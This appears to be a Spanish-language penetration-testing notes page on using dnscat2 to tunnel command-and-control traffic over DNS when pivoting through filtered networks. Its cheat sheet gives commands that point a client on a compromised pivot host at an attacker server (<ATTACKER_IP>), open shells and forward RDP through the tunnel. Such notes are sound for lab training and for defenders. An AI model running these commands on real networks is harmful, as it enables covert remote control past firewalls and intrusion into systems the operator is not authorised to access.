---
tags:
  - pivoting
  - dns
  - tunneling
---
## Conceptos Clave (TL;DR)

* **Dnscat2** encapsula un canal C2/túnel dentro de consultas y respuestas **DNS**, útil cuando sólo se permite tráfico DNS saliente (puerto 53).
* Aprovecha que muchas redes resuelven DNS libremente aunque bloqueen el resto del egress; el tráfico se oculta en subdominios y registros TXT.
* Consta de servidor (en el atacante, autoritativo para un dominio) y cliente (en el pivote/víctima).
* Es lento por naturaleza (overhead de DNS) pero muy evasivo frente a firewalls estrictos.

## Herramientas Clave

* **dnscat2-server** (Ruby, en el atacante).
* **dnscat2 client** (en el pivote).

## Metodología Paso a Paso

### Fase 1: Preparar el servidor
Arrancar dnscat2-server asociado a un dominio que delegue DNS al atacante (o modo directo IP en labs).

### Fase 2: Lanzar el cliente
Ejecutar el cliente en el pivote apuntando al dominio/servidor; se establece la sesión por DNS.

### Fase 3: Operar
Desde la consola del servidor, abrir shells, port forwards o ejecutar comandos a través del túnel DNS.

## Cheat Sheet de Comandos

```bash
# SERVIDOR (atacante) — asociado a un dominio delegado
ruby dnscat2.rb tunnel.example.com
# modo directo (labs, sin dominio): el cliente apunta a la IP del server

# CLIENTE (pivote) — por dominio
./dnscat2 tunnel.example.com
# CLIENTE — directo a IP del servidor (labs)
./dnscat2 --dns server=<ATTACKER_IP>,port=53 --secret=<KEY>

# En la consola del servidor dnscat2
windows                 # listar sesiones
window -i 1             # interactuar con una sesión
listen 127.0.0.1:3389 10.10.20.50:3389   # port forward por el túnel DNS
```

## "Gotchas" y Troubleshooting

* **Dominio delegado**: Para uso realista necesitas un dominio cuyo NS apunte a tu servidor; en labs se usa el modo directo a IP.
* **Lentitud**: El tunneling DNS es lento; úsalo para C2/comandos, no para transferencias grandes.
* **Puerto 53**: Es la última baza cuando todo lo demás está filtrado; verifica primero que el egress DNS funciona (`nslookup` a un dominio externo).
* **Secret/cifrado**: dnscat2 cifra por defecto; conserva el `--secret` que imprime el servidor para que el cliente valide.
